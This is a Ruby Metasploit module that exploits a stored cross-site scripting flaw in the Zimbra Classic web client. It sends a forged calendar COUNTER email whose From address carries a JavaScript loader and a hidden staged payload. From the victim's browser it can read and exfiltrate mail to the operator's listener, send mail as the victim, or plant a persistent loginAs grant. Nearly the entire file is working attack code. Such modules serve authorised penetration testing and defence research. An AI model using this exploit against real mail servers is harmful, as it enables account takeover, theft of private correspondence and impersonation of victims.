# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'cgi'
require 'json'
require 'rex/random_identifier'
require 'uri'
require 'msf/core/exploit/remote/http/zimbra/calendar'
require 'msf/core/exploit/remote/http/zimbra/xss'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpServer
  include Msf::Exploit::Remote::SMTPDeliver
  include Msf::Exploit::Remote::HTTP::Zimbra::Calendar
  include Msf::Exploit::Remote::HTTP::Zimbra::Xss
  prepend Msf::Exploit::Remote::AutoCheck

  MAX_SEQUENCE = 2_147_483_647

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra Collaboration Classic Client COUNTER Sender Stored XSS',
        'Description' => %q{
          Zimbra Collaboration processes an unauthenticated iCalendar COUNTER
          email without binding the attendee to the SMTP sender. The Classic web
          client then inserts the message's decoded RFC From address into the
          invitation banner without HTML encoding it. A quoted local part can
          therefore execute attacker-controlled JavaScript in the authenticated
          Zimbra origin when the recipient selects the stored message.

          PROBE sends a staged payload that redirects the affected browser to this
          module's HTTP listener and reports the target only after that independent
          callback. CUSTOM sends operator-supplied JavaScript and exits after SMTP
          acceptance; that action does not independently verify execution.
          READ_MAIL collects complete messages as loot, SEND_MAIL sends from the
          victim account, and GRANT_LOGINAS creates a persistent mailbox grant.

          The message requires no matching appointment. The target account must use
          the Classic client with Calendar enabled and expose the COUNTER invitation
          banner, normally by selecting the message in the right-side reading pane.
          The published advisory identifies versions before 10.1.21 as affected.
          Zimbra 10.1.21 HTML-encodes this value before rendering it. The module
          was tested on 10.1.16, with fixed-client controls on 10.1.21 and 10.1.22.
        },
        'Author' => [
          'Crypto-Cat' # Discovery, research, PoC, and module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93647'],
          ['URL', 'https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93647.md']
        ],
        'Actions' => [
          ['PROBE', { 'Description' => 'Deliver XSS and wait for an independent browser callback' }],
          ['CUSTOM', { 'Description' => 'Deliver operator-supplied JavaScript without callback verification' }]
        ] + Msf::Exploit::Remote::HTTP::Zimbra::Xss::ACTIONS,
        'DefaultAction' => 'PROBE',
        'DefaultOptions' => {
          'RPORT' => 25,
          'MAILFROM' => nil,
          'SUBJECT' => 'Proposed new meeting time',
          'AutoCheck' => false
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [EVENT_DEPENDENT],
          'SideEffects' => [IOC_IN_LOGS, ARTIFACTS_ON_DISK, CONFIG_CHANGES, SCREEN_EFFECTS]
        }
      )
    )

    register_options(
      [
        OptString.new('FROM_DOMAIN', [false, 'Domain used in the malicious RFC From address; defaults to the MAILFROM domain']),
        OptString.new('UID', [false, 'iCalendar UID; a fresh value is generated when empty']),
        OptInt.new('SEQUENCE', [true, 'COUNTER sequence number', 1]),
        OptString.new('JAVASCRIPT', [false, 'JavaScript used by CUSTOM'], conditions: ['ACTION', '==', 'CUSTOM']),
        OptPath.new('JAVASCRIPT_FILE', [false, 'File containing JavaScript used by CUSTOM'], conditions: ['ACTION', '==', 'CUSTOM']),
        OptBool.new('EXIT_ON_CALLBACK', [true, 'Finish PROBE after its first valid callback', true], conditions: ['ACTION', '==', 'PROBE'])
      ]
    )
    # SMTPDeliver registers RHOST separately, but inline console targets use RHOSTS.
    deregister_options('RHOSTS', 'RHOST')
    register_options([Opt::RHOSTS(nil, true, 'The single SMTP relay for mail delivery')])
  end

  def validate
    targets = Msf::RhostsWalker.new(datastore['RHOSTS'], datastore)
    if targets.to_enum.take(2).length > 1
      raise Msf::OptionValidateError, { 'RHOSTS' => 'Specify exactly one SMTP relay.' }
    end

    super
  end

  def check
    reason = option_error
    return Msf::Exploit::CheckCode::Unknown(reason) if reason

    cleanup_error = nil
    result = begin
      connect
      if banner.to_s.start_with?('220')
        Msf::Exploit::CheckCode::Unknown('SMTP is reachable; a stored-message browser test is needed to identify Zimbra COUNTER XSS')
      else
        Msf::Exploit::CheckCode::Unknown('SMTP did not return a 220 banner')
      end
    rescue IOError, Rex::SocketError, SystemCallError, Timeout::Error, OpenSSL::SSL::SSLError => e
      Msf::Exploit::CheckCode::Unknown("SMTP probe failed: #{e.message.dump}")
    ensure
      begin
        disconnect if connected? || sock
      rescue IOError, Rex::SocketError, SystemCallError, Timeout::Error, OpenSSL::SSL::SSLError => e
        cleanup_error = e
      ensure
        @connected = false
      end
    end
    cleanup_error ? Msf::Exploit::CheckCode::Unknown("SMTP cleanup failed: #{cleanup_error.message.dump}") : result
  end

  def run
    validate_options!

    if action.name == 'PROBE'
      @callback_token = Rex::Text.rand_text_alphanumeric(32)
      @callback_received = false
      @callback_error = nil
      @callback_event = Rex::Sync::Event.new(false, false)
      @callback_mutex = Mutex.new
      zimbra_xss_start_service(0)
      primer
      datastore['EXIT_ON_CALLBACK'] ? @callback_event.wait(nil) : service.wait
      fail_with(Failure::Unknown, "JavaScript executed, but recording its result failed (#{@callback_error.class})") if @callback_error
    elsif zimbra_xss_action?
      @mailbox_reported = false
      print_warning("If the result is interrupted, inspect the loginAs permission for #{datastore['GRANTEE']} before retrying") if action.name == 'GRANT_LOGINAS'
      print_warning("If the result is interrupted, establish that the send has settled, then inspect Sent and #{datastore['RECIPIENT']} before retrying") if action.name == 'SEND_MAIL'
      deliver_stage(zimbra_xss_start)
      print_status('Waiting for the recipient to select the message and complete the mailbox operation')
      result = zimbra_xss_wait
      fail_with(Failure::UnexpectedReply, "Browser reported #{result[:details]['message'].dump}") if result[:kind] == 'error'

      print_good("#{action.name} completed: #{result[:details].to_json}")
      if action.name == 'GRANT_LOGINAS' && result[:details]['preexisting'] == false && result[:details]['changed'] == true
        print_warning('The loginAs grant remains; confirm it is the grant this run requested before using zimbra_loginas_delegation ACTION REVOKE')
      end
    else
      deliver_stage(custom_javascript)
      print_warning('SMTP acceptance does not independently verify JavaScript execution')
    end
  ensure
    @callback_token = nil
  end

  def primer
    # A URL extracted from the message must not count as script execution.
    callback = "#{(get_uri + '?token=').to_json}+#{@callback_token.reverse.to_json}.split('').reverse().join('')"
    deliver_stage("if(top.appCtxt&&top.ZmInvite){top.location.href=#{callback}}")
    print_status('Waiting for the recipient to select the message in the Classic right-side reading pane')
  end

  def on_request_uri(cli, request)
    if zimbra_xss_action?
      zimbra_xss_on_request(cli, request) do |result|
        service = report_smtp_service
        if result[:kind] == 'mail'
          path = zimbra_xss_store_loot('zimbra.xss.message', 'message/rfc822', result[:data], "message_#{result[:id].tr(':', '_')}.eml", "#{datastore['MAILTO']} message #{result[:id]}", service: service)
          print_good("Message #{result[:id]} saved to #{path}")
        elsif result[:kind] == 'complete'
          path = zimbra_xss_store_loot('zimbra.xss.result', 'application/json', result[:details].to_json, 'mailbox_result.json', "#{action.name} for #{datastore['MAILTO']}", service: service)
          print_good("Mailbox operation result saved to #{path}")
        end
        unless @mailbox_reported
          report_browser_execution(cli, request, "Classic COUNTER JavaScript reported #{action.name} from #{result[:origin]}")
          @mailbox_reported = true
        end
      end
      return
    end
    unless @callback_token && request.method == 'GET' && request.uri == "#{get_resource}?token=#{@callback_token}"
      send_not_found(cli)
      return
    end

    @callback_mutex.synchronize do
      unless @callback_received
        @callback_received = true
        user_agent = request.headers['User-Agent'].to_s
        proof = "Classic COUNTER JavaScript callback received from #{cli.peerhost}"
        print_good(user_agent.blank? ? proof : "#{proof} with #{user_agent.dump}")
        begin
          report_browser_execution(cli, request, proof)
        rescue StandardError => e
          @callback_error = e
          elog('Unable to record the Zimbra COUNTER callback', error: e)
          @callback_event.set
          raise
        end
      end

      begin
        send_response(
          cli,
          '<!doctype html><meta charset="utf-8"><title>Complete</title>' \
          '<p>You may close this tab.</p>',
          'Cache-Control' => 'no-store'
        )
      ensure
        # A failed acknowledgement must not strand an accepted callback.
        @callback_event.set
      end
    end
  end

  def report_browser_execution(cli, request, proof)
    report_user_agent(cli.peerhost, request) if request.headers['User-Agent'].present?
    service = report_smtp_service
    report_vuln(
      host: rhost,
      name: 'Zimbra Classic Client COUNTER Sender Stored XSS',
      refs: references,
      info: "#{proof}; message recipient #{datastore['MAILTO']}",
      service: service
    )
  end

  def zimbra_xss_service
    report_smtp_service
  end

  private

  def validate_options!
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
  end

  def option_error
    reason = zimbra_xss_option_error
    return reason if reason

    %w[MAILFROM MAILTO SUBJECT].each do |name|
      reason = text_error(datastore[name], name, name == 'SUBJECT' ? MAX_HEADER_TEXT_BYTES : MAX_ADDRESS_BYTES)
      return reason if reason
    end
    # These are ordinary envelope addresses; the quoted From carrier is built later.
    %w[MAILFROM MAILTO].each do |name|
      value = datastore[name]
      return "#{name} must be an unquoted ASCII email address with a hostname domain" unless value.ascii_only? && value.match?(URI::MailTo::EMAIL_REGEXP)
    end

    reason = text_error(datastore['UID'].to_s, 'UID', MAX_HEADER_TEXT_BYTES, allow_empty: true)
    return reason if reason
    return "SEQUENCE must be between 0 and #{MAX_SEQUENCE}" unless datastore['SEQUENCE'].between?(0, MAX_SEQUENCE)

    from_domain = resolved_from_domain
    return 'FROM_DOMAIN must be a valid FQDN' unless valid_fqdn?(from_domain)

    if action.name == 'CUSTOM'
      javascript = utf8_text(datastore['JAVASCRIPT'])
      javascript_file = utf8_text(datastore['JAVASCRIPT_FILE'])
      return 'JAVASCRIPT must contain valid UTF-8' if datastore['JAVASCRIPT'] && !javascript
      return 'JAVASCRIPT_FILE must contain valid UTF-8' if datastore['JAVASCRIPT_FILE'] && !javascript_file
      return 'JAVASCRIPT_FILE must not contain a NUL byte' if javascript_file&.include?("\x00")
      return 'Set exactly one of JAVASCRIPT or JAVASCRIPT_FILE for CUSTOM' if javascript.present? == javascript_file.present?
    end

    nil
  end

  def utf8_text(value)
    return unless value.is_a?(String) && value.valid_encoding?

    value.encode(::Encoding::UTF_8)
  rescue ::EncodingError
    nil
  end

  def text_error(value, name, maximum, allow_empty: false)
    value = utf8_text(value)
    return "#{name} must contain valid UTF-8 text" unless value
    return "#{name} must be nonempty" if value.blank? && !allow_empty
    return "#{name} must not contain a control character" if value.match?(/[\x00-\x1f\x7f]/)
    return "#{name} must contain at most #{maximum} bytes" if value.bytesize > maximum

    nil
  end

  def resolved_from_domain
    value = datastore['FROM_DOMAIN']
    value.nil? || value.empty? ? datastore['MAILFROM'].to_s.rpartition('@').last : value
  end

  def valid_fqdn?(value)
    return false unless value.is_a?(String) && value.ascii_only? && value.bytesize <= 253 && value.include?('.')

    value.split('.', -1).all? do |label|
      label.bytesize <= 63 && label.match?(/\A[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?\z/)
    end
  end

  def custom_javascript
    javascript = if utf8_text(datastore['JAVASCRIPT']).present?
                   utf8_text(datastore['JAVASCRIPT'])
                 else
                   ::File.binread(utf8_text(datastore['JAVASCRIPT_FILE'])).force_encoding(::Encoding::UTF_8)
                 end
    javascript = utf8_text(javascript)
    fail_with(Failure::BadConfig, 'JavaScript must contain valid UTF-8') unless javascript
    fail_with(Failure::BadConfig, 'JavaScript must not be empty') if javascript.blank?

    javascript
  rescue SystemCallError => e
    fail_with(Failure::BadConfig, "Could not read JAVASCRIPT_FILE: #{e.message}")
  end

  def deliver_stage(javascript)
    context = message_context
    print_status("Delivering malicious COUNTER UID #{context[:uid]} to #{context[:recipient]}")
    begin
      response = zimbra_xss_send_message(build_message(context, javascript).to_s)
    rescue Msf::Exploit::Remote::HTTP::Zimbra::Xss::SmtpAuthenticationError => e
      fail_with(Failure::NoAccess, e.message)
    rescue IOError, Rex::SocketError, Errno::ECONNRESET, Errno::EPIPE, Timeout::Error, OpenSSL::SSL::SSLError => e
      elog('SMTP delivery was interrupted', error: e)
    end
    if response.blank?
      fail_with(Failure::Unreachable, "SMTP did not confirm delivery of COUNTER UID #{context[:uid]}; the message may already be stored. Inspect #{context[:recipient]} before retrying")
    end
    fail_with(Failure::UnexpectedReply, "SMTP delivery returned #{response.lines.last.to_s.strip.dump}") unless response.start_with?('250')

    zimbra_xss_report_smtp_acceptance
    print_good("SMTP accepted the stored COUNTER message (#{response.lines.last.to_s.strip.dump})")
  end

  def message_context
    now = Time.now.utc
    # RFC 5321 limits a local part to 64 octets; this quoted bootstrap uses 62.
    # Inline image handlers resolve x/y to read-only HTMLImageElement properties.
    identifiers = Rex::RandomIdentifier::Generator.new(language: :javascript, min_length: 1, max_length: 1, first_char_set: Rex::Text::LowerAlpha.delete('xy'))
    frame_index = identifiers[:frame_index]
    stage_id = identifiers[:stage_id]
    # Classic renders the HTML body in a same-origin frame. The compact reverse
    # loop relies on the right-side reading pane placing that frame last.
    bootstrap = %(<img src=#{identifiers[:image_source]} onerror='for(#{frame_index}=length;#{frame_index}--;)eval(top[#{frame_index}].#{stage_id}.value)'>)
    {
      recipient: datastore['MAILTO'],
      from_header: %("#{bootstrap}"@#{resolved_from_domain}),
      stage_id: stage_id,
      uid: utf8_text(datastore['UID'].to_s).presence || SecureRandom.uuid,
      subject: utf8_text(datastore['SUBJECT']),
      sequence: datastore['SEQUENCE'],
      stamp: now.strftime('%Y%m%dT%H%M%SZ'),
      start_time: (now + 172_800).strftime('%Y%m%dT%H%M%SZ'),
      end_time: (now + 176_400).strftime('%Y%m%dT%H%M%SZ')
    }
  end

  def build_message(context, javascript)
    message = Rex::MIME::Message.new
    message.mime_defaults
    message.from = context[:from_header]
    message.to = context[:recipient]
    message.subject = context[:subject]
    message.header.set('Content-Class', 'urn:content-classes:calendarmessage')

    alternative = Rex::MIME::Message.new
    alternative.add_part(encoded('A new meeting time was proposed.'), 'text/plain; charset="utf-8"', 'base64')
    alternative.add_part(encoded(stage_html(javascript, context[:stage_id])), 'text/html; charset="utf-8"', 'base64')
    message.add_part(alternative.to_s, "multipart/alternative; boundary=\"#{alternative.bound}\"", nil)
    message.add_part(
      encoded(calendar_body(context)),
      'text/calendar; method="COUNTER"; charset="utf-8"',
      'base64'
    )
    message
  end

  def encoded(value)
    Rex::Text.encode_base64(value, "\r\n")
  end

  def stage_html(javascript, stage_id)
    # JSON preserves the exact script across HTML's newline/NUL normalization;
    # HTML escaping then keeps closing tags and entities inside the textarea.
    # The From handler evaluates this wrapper through the matching element ID.
    escaped = CGI.escapeHTML("eval(#{JSON.generate(javascript, ascii_only: true)})")
    %(<textarea id=#{stage_id} style="display:none">#{escaped}</textarea>)
  end

  def calendar_body(context)
    # CAL-ADDRESS is a URI: encode the quoted From local part while preserving
    # the identity that Zimbra decodes into the COUNTER attendee.
    attendee = uri_encode_address(context[:from_header])
    [
      'BEGIN:VCALENDAR',
      'VERSION:2.0',
      "PRODID:-//#{zimbra_ical_text(Faker::App.name)}//#{Faker::App.version}//EN",
      'METHOD:COUNTER',
      'BEGIN:VEVENT',
      "UID:#{zimbra_ical_text(context[:uid])}",
      "DTSTAMP:#{context[:stamp]}",
      "SEQUENCE:#{context[:sequence]}",
      "DTSTART:#{context[:start_time]}",
      "DTEND:#{context[:end_time]}",
      "ORGANIZER:mailto:#{context[:recipient]}",
      "ATTENDEE;PARTSTAT=TENTATIVE:mailto:#{attendee}",
      "SUMMARY:Proposed time #{zimbra_ical_text(context[:uid])}",
      'END:VEVENT',
      'END:VCALENDAR'
    ].map { |field| zimbra_ical_fold(field) }.join("\r\n") + "\r\n"
  end

  def uri_encode_address(address)
    URI::DEFAULT_PARSER.escape(address, /[^A-Za-z0-9@.]/)
  end

  def report_smtp_service
    common = { host: rhost, port: rport, proto: 'tcp' }
    tcp_service = common.merge(name: 'tcp', parents: nil)
    report_service(
      common.merge(
        name: 'zimbra-counter-smtp',
        info: 'Zimbra iCalendar COUNTER email processor',
        parents: common.merge(name: 'smtp', parents: tcp_service)
      )
    )
  end
end
